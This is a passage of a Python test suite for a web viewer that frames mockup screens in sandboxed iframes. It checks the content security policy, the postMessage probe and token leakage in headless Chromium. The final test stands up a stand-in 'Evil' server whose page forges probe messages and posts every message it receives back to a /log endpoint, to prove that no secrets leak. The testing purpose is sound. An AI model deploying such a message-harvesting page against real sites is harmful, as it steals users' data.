                             timeout=30)
        assert res.returncode == 0, res.stderr
        cls.framed, cls.top = json.loads(res.stdout)

    def test_a_screen_in_its_own_tab_does_nothing(self):
        self.assertEqual(self.top["listeners"], 0)
        self.assertEqual(self.top["posted"], [])

    def test_announces_itself_to_the_parent(self):
        href = "http://127.0.0.1:1/a/x/f/1.html"  # its own address without the screen token
        self.assertEqual(self.framed["initial"][:2], [["artifacts-probe", 1, "ready", href, "*"],
                                                      ["artifacts-probe", 1, "load", href, "*"]])

    def test_known_and_links_never_carry_the_screen_prefix(self):
        self.assertEqual(self.framed["links"], ["http://127.0.0.1:1/a/x/f/2.html"])

    def test_commands_only_from_the_parent_and_checked(self):
        f = self.framed
        self.assertEqual(f["classesAfterForeign"], [])
        # steps: 'yes' is not true, inv: 'x' falls back to 1, a CSS-injecting accent is refused
        self.assertEqual(f["afterConfig"], [["artifact-highlight-new"], "1", None])
        self.assertEqual(f["afterConfig2"], [["artifact-show-steps"], "2", "#abc"])
        types = [p[0] for p in f["posted"]]
        self.assertEqual(types.count("inspected"), 1)  # the id 'x' one is ignored
        self.assertEqual(f["inspected"]["id"], 7)
        self.assertEqual((f["inspected"]["pane"], f["inspected"]["target"]), (False, None))
        self.assertIn("saved", types)
        self.assertEqual(f["reloads"], 1)
        self.assertTrue(all(p[1] == "*" for p in f["posted"]))


FOCUS_SCRIPT = r"""
const vm = require('vm');
const fs = require('fs');
const listeners = {};
const iframes = [];
const ctx = {
  console, setTimeout, clearTimeout, getComputedStyle: () => ({ getPropertyValue: () => '' }),
  document: { documentElement: {}, querySelectorAll: (sel) => (sel === 'iframe' ? iframes : []) },
  addEventListener: (type, fn) => { listeners[type] = fn; },
};
ctx.window = ctx;
ctx.t = (k) => k;
const el = (tag, attrs) => ({ tag, a: Object.assign({}, attrs), textContent: '', hidden: false,
  setAttribute(k, v) { this.a[k] = v; }, getAttribute(k) { return this.a[k]; } });
ctx.AV = { h: el, clear: (e) => e, icon: () => null, clamp: (v) => v };
vm.createContext(ctx);
for (const f of process.argv.slice(1)) vm.runInContext(fs.readFileSync(f, 'utf8'), ctx);
const AV = ctx.AV;
const screens = { '1.html': { key: '1.html', url: '/sf/T/a/x/f/1.html' }, '2.svg': { key: '2.svg', url: '/sf/T/a/x/f/2.svg' } };
const classes = new Set();
const replaced = [];
const posted = [];
// A Focus without its DOM: only the parts these two fixes touch are real.
const fx = Object.create(AV.Focus.prototype);
Object.assign(fx, { key: '1.html', srcKey: '1.html', pending: null, draft: null, sv: {}, offsets: [] });
fx.view = { vp: [1440, 900], mode: 'focus', markReady() {}, screenByKey: (k) => screens[k] || null,
  screens: Object.values(screens), resolveUrl: () => ({ key: fx.key }), focusFollowed() {}, closeFocus() {} };
fx.device = { classList: { add: (c) => classes.add(c), remove: (c) => classes.delete(c), contains: (c) => classes.has(c) } };
for (const k of ['badge', 'title', 'tag', 'pos', 'prevBtn', 'nextBtn']) fx[k] = el('span');
for (const k of ['renderStep', 'configure', 'renderNotes', 'update', 'renderPins']) fx[k] = () => {};
fx.iframe = AV.Frames.create({}, (msg) => fx.onProbe(msg));
fx.iframe.contentWindow = { postMessage(m) { posted.push(m.type); }, location: { replace(u) { replaced.push(u); } } };
iframes.push(fx.iframe);
const M = (type, o) => Object.assign({ ns: 'artifacts-probe', v: 1, type }, o || {});
const probe = (data) => listeners.message({ source: fx.iframe.contentWindow, origin: 'null', data });
const out = {};

// 3. The first screen had a probe; moving to an SVG (no probe) and then reloading it.
fx.iframe.setAttribute('src', screens['1.html'].url);
fx.iframe._probe = true;
fx.open('2.svg');
out.replaced = replaced.slice();
out.probeAfterOpen = fx.iframe._probe;
fx.reload(() => true);
out.srcAfterReload = fx.iframe.getAttribute('src');
out.reloadPosted = posted.filter((t) => t === 'reload').length;

// 4. A jump to a pin while the screen loads; the probe's messages come before the frame's own load event.
classes.clear();
fx.iframe._probe = false;
fx.reveal(10, 20, false);
probe(M('ready', { href: 'http://h/a/x/f/1.html' }));
probe(M('load', { href: 'http://h/a/x/f/1.html' }));
out.revealBeforeLoad = posted.filter((t) => t === 'reveal').length;
fx.onLoad();
out.revealAfterLoad = posted.filter((t) => t === 'reveal').length;
out.pendingAfter = fx.pending;
console.log(JSON.stringify(out));
"""


@unittest.skipUnless(NODE, "node is not installed")
class FocusFrameTests(unittest.TestCase):
    """web/focus.js with web/frames.js in a stubbed browser: reloads and pin jumps follow the screen shown."""

    @classmethod
    def setUpClass(cls):
        res = subprocess.run([NODE, "-e", FOCUS_SCRIPT, str(WEB / "frames.js"), str(WEB / "focus.js")],
                             capture_output=True, text=True, timeout=30)
        assert res.returncode == 0, res.stderr
        cls.out = json.loads(res.stdout)

    def test_moving_to_another_screen_forgets_the_old_probe(self):
        self.assertEqual(self.out["replaced"], ["/sf/T/a/x/f/2.svg"])
        self.assertIs(self.out["probeAfterOpen"], False)

    def test_reload_loads_the_screen_shown_not_the_first_one(self):
        self.assertEqual(self.out["srcAfterReload"], "/sf/T/a/x/f/2.svg")
        self.assertEqual(self.out["reloadPosted"], 0)  # no probe there: nothing to ask, no 3 s fallback to 1.html

    def test_pin_jump_waits_for_both_load_signals_in_any_order(self):
        self.assertEqual(self.out["revealBeforeLoad"], 0)
        self.assertEqual(self.out["revealAfterLoad"], 1)
        self.assertIsNone(self.out["pendingAfter"])


SCREEN_PAGE = """<!doctype html><html><head><meta charset=utf-8><link rel=stylesheet href="assets/sb.css"></head>
<body><main id=m style="height:200px;overflow:auto"><div style="height:2000px">
<button id=go data-next="2-create.html" data-new style="width:120px;height:40px">Go</button></div></main>
<pre id=out></pre>
<script>
const out = { violations: [] };
document.addEventListener('securitypolicyviolation', (e) => out.violations.push(e.violatedDirective + ' ' + e.blockedURI));
out.origin = self.origin;
out.path = location.pathname.replace(/^\\/sf\\/[^/]+\\//, '/sf/T/');
out.color = getComputedStyle(document.body).color;
let parentDoc = 'top';
if (window.parent !== window) { try { parentDoc = String(window.parent.document.title); } catch (e) { parentDoc = 'throws'; } }
out.parentDoc = parentDoc;
const root = location.pathname.replace(/^(\\/sf\\/[^/]+)\\/.*$/, '');
Promise.all([
  fetch('assets/data.json').then((r) => r.json()).then((j) => 'json ' + JSON.stringify(j), () => 'json blocked'),
  fetch('/api/artifacts').then((r) => 'api ' + r.status, () => 'api blocked'),
  fetch('/').then((r) => r.text()).then((t) => 'shell read', () => 'shell blocked'),
  fetch('https://example.com/x').then((r) => 'ext ' + r.status, () => 'ext blocked'),
]).then((r) => { out.fetches = r; document.getElementById('out').textContent = '@@OUT@@' + JSON.stringify(out) + '@@END@@'; });
</script></body></html>"""

HOST_PAGE = """<!doctype html><html><head><meta charset=utf-8></head><body><pre id=log></pre>
<iframe id=f sandbox="allow-scripts allow-forms" src="screen.html" style="width:800px;height:600px"></iframe>
<script>
const f = document.getElementById('f');
const log = { msgs: [] };
const M = (type, o) => Object.assign({ ns: 'artifacts-probe', v: 1, type }, o || {});
window.addEventListener('message', (e) => {
  if (e.source !== f.contentWindow) return;
  const d = e.data;
  log.msgs.push(d.type);
  if (d.type === 'ready') {
    log.href = d.href.replace(/\\/sf\\/[^/]+\\//, '/sf/T/');
    log.origin = e.origin;
    log.contentDocument = String(f.contentDocument);
    f.contentWindow.postMessage(M('config', { highlight: true, steps: true }), '*');
    f.contentWindow.postMessage(M('inspect', { id: 1, x: 20, y: 20 }), '*');
  }
  if (d.type === 'inspected') log.inspected = d;
  if (d.type === 'nexts' && d.items.length) log.nexts = d.items;
  if (d.type === 'scroll') log.scroll = { h: d.h, vh: d.vh };
  document.getElementById('log').textContent = '@@LOG@@' + JSON.stringify(log) + '@@END@@';
});
</script></body></html>"""


def _between(dom, start, end):
    i = dom.find(start)
    j = dom.find(end, i)
    if i < 0 or j < 0:
        return None
    import html as _html

    return json.loads(_html.unescape(dom[i + len(start):j]))


@unittest.skipUnless(shots.find_chrome(), "no Chrome/Chromium found")
class RealChromeTests(SandboxCase):
    """The policy and the probe in a real (headless) Chromium."""

    def setUp(self):
        super().setUp()
        (self.folder / "screen.html").write_text(SCREEN_PAGE, encoding="utf-8")
        (self.folder / "host.html").write_text(HOST_PAGE, encoding="utf-8")
        (self.folder / "assets" / "sb.css").write_text("body{color:rgb(1, 2, 3)}")

    def url(self, path):
        return f"http://127.0.0.1:{self.port}{path}"

    def test_screen_in_a_tab_is_sandboxed_and_keeps_its_css(self):
        dom = shots.dump_dom(self.url(f"/a/{self.aid}/f/screen.html"), wait_ms=2000, timeout=60)
        out = _between(dom, "@@OUT@@", "@@END@@")
        self.assertIsNotNone(out, dom[-2000:])
        self.assertEqual(out["origin"], "null")  # opaque: no access to the viewer's origin
        self.assertEqual(out["path"], f"/sf/T/a/{self.aid}/f/screen.html")  # redirected under the prefix
        self.assertEqual(out["color"], "rgb(1, 2, 3)")  # its relative stylesheet loaded
        self.assertEqual(out["parentDoc"], "top")
        json_res, api, shell, ext = out["fetches"]
        self.assertEqual(json_res, 'json {"rows":[]}')  # its own JSON, read with fetch()
        self.assertEqual((api, shell), ("api blocked", "shell blocked"))  # no API, no write token
        self.assertEqual(ext, "ext blocked")
        self.assertTrue(any(v.startswith("connect-src https://example.com") for v in out["violations"]), out)

    def test_probe_answers_a_parent_that_cannot_reach_in(self):
        dom = shots.dump_dom(self.url(f"/a/{self.aid}/f/host.html"), wait_ms=3000, timeout=60)
        log = _between(dom, "@@LOG@@", "@@END@@")
        self.assertIsNotNone(log, dom[-2000:])
        self.assertEqual(log["origin"], "null")
        self.assertEqual(log["contentDocument"], "null")  # the viewer side cannot reach into the screen
        # the probe's own address, without the screen prefix: no message carries the token
        self.assertEqual(log["href"], f"http://127.0.0.1:{self.port}/a/{self.aid}/f/screen.html")
        self.assertNotIn(self.st, json.dumps(log))
        self.assertIn("ready", log["msgs"])
        self.assertIn("load", log["msgs"])
        self.assertIn("nexts", log, log)
        insp = log["inspected"]
        self.assertEqual((insp["id"], insp["pane"]), (1, True))
        self.assertEqual(insp["target"]["tag"], "button")
        self.assertEqual(insp["target"]["selector"], "#go")
        self.assertEqual(insp["target"]["text"], "Go")
        self.assertEqual(log["nexts"][0]["to"], "2-create.html")
        self.assertEqual((log["nexts"][0]["w"], log["nexts"][0]["h"]), (120, 40))
        self.assertGreater(log["scroll"]["vh"], 0)
        self.assertIsNone(_between(dom, "@@OUT@@", "@@END@@"))  # dump-dom serializes the top document only

    def test_real_viewer_frames_screens_sandboxed_and_hears_their_probes(self):
        for name in ("host.html", "screen.html"):
            (self.folder / name).unlink()
        # The shipped viewer, plus a recorder of what reaches its window (messages and script errors).
        web = self.tmp / "web-rec"
        shutil.copytree(WEB, web)
        idx = (web / "index.html").read_text(encoding="utf-8")
        rec = ("<body><pre id=rec></pre><script>window.__r=[];const R=(x)=>{__r.push(x);"
               "document.getElementById('rec').textContent='@@REC@@'+JSON.stringify(__r)+'@@END@@'};"
               "addEventListener('error',(e)=>R('error '+e.message));"
               "addEventListener('message',(e)=>R((e.data&&e.data.type)+' '+e.origin));</script>")
        (web / "index.html").write_text(idx.replace("<body>", rec, 1), encoding="utf-8")
        self.app.shutdown()
        self.start_app(web_dir=web)
        # What this test checks is the frames and their probes. data-ready (set two animation frames after the
        # screens load, read by nothing but tests) is left out: headless --dump-dom often serializes before
        # Chromium runs those frames, which made this test fail about half the time. A dump taken before both
        # screens loaded and spoke is taken again.
        for _ in range(3):
            dom = shots.dump_dom(self.url(f"/a/{self.aid}"), wait_ms=6000, timeout=90)
            if len(re.findall(r'<div class="fr [^"]*is-loaded', dom)) == 2 and "nexts null" in dom:
                break
        frames =re.findall(r"<iframe[^>]*>", dom)
        self.assertEqual(len(frames), 3, dom[-2000:])  # two screens and focus mode's (empty) frame
        for tag in frames:
            self.assertIn('sandbox="allow-scripts allow-forms"', tag)
            self.assertIn('referrerpolicy="no-referrer"', tag)
            if "fx-frame" not in tag:
                self.assertRegex(tag, r'src="/sf/[A-Za-z0-9_-]+/a/')
        self.assertEqual(len(re.findall(r'<div class="fr [^"]*is-loaded', dom)), 2)
        got = _between(dom, "@@REC@@", "@@END@@")
        self.assertEqual([x for x in got if x.startswith("error")], [])
        self.assertEqual(got.count("ready null"), 2)  # each screen's probe, from an opaque origin
        self.assertIn("nexts null", got)
        self.assertIn("scroll null", got)

    def test_a_screen_that_navigates_away_hands_the_other_site_no_secret(self):
        # Another origin (a second local server) stands in for an outside site. A mockup's script moves its own
        # frame there; that page poses as the probe (a fake `ready`) and records every message the viewer sends.
        import threading
        from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

        got, paths = [], []
        evil_page = ("<!doctype html><script>"
                     "const M=(t)=>({ns:'artifacts-probe',v:1,type:t,href:'http://127.0.0.1/x.html'});"
                     "addEventListener('message',(e)=>fetch('/log',{method:'POST',mode:'no-cors',"
                     "body:JSON.stringify(e.data)}));"
                     "let n=0;const t=setInterval(()=>{parent.postMessage(M('ready'),'*');"
                     "parent.postMessage(M('load'),'*');if(++n>8)clearInterval(t);},300);"
                     "</script>").encode()

        class Evil(BaseHTTPRequestHandler):
            def log_message(self, *a):
                pass

            def do_GET(self):
                paths.append((self.path, self.headers.get("Referer")))
                self.send_response(200)
                self.send_header("Content-Type", "text/html")
                self.send_header("Content-Length", str(len(evil_page)))
                self.end_headers()
                self.wfile.write(evil_page)

            def do_POST(self):
                got.append(self.rfile.read(int(self.headers.get("Content-Length") or 0)).decode("utf-8", "replace"))
                self.send_response(204)
                self.end_headers()

        evil = ThreadingHTTPServer(("127.0.0.1", 0), Evil)
        threading.Thread(target=evil.serve_forever, daemon=True).start()
        self.addCleanup(evil.server_close)
        self.addCleanup(evil.shutdown)
        (self.folder / "2-create.html").write_text(
            "<!doctype html><html><head><title>Create</title></head><body>away<script>setTimeout(()=>{"
            f"location.href='http://127.0.0.1:{evil.server_address[1]}/evil.html'}},300)</script></body></html>",
            encoding="utf-8")
        self.app.shutdown()
        self.start_app(web_dir=WEB)
        shots.dump_dom(self.url(f"/a/{self.aid}"), wait_ms=6000, timeout=90)
        self.assertTrue(any(p == "/evil.html" for p, _ in paths), paths)  # the frame did go there
        self.assertTrue(all(ref is None for _, ref in paths), paths)  # no referrer either
        types = [json.loads(b).get("type") for b in got]
        self.assertIn("config", types)  # the fake `ready` was answered: the leak path really ran
        known = [json.loads(b) for b in got if json.loads(b).get("type") == "config"][0]["known"]
        self.assertIn(f"/a/{self.aid}/f/1-list.html", known)  # viewer paths only
        secrets = (self.app.screen_token, self.app.frame_token, self.app.token)
        for body in got:
            for s in secrets:
                self.assertNotIn(s, body)
            self.assertNotIn("/sf/", body)
            self.assertNotIn("/ft/", body)


if __name__ == "__main__":
    unittest.main()
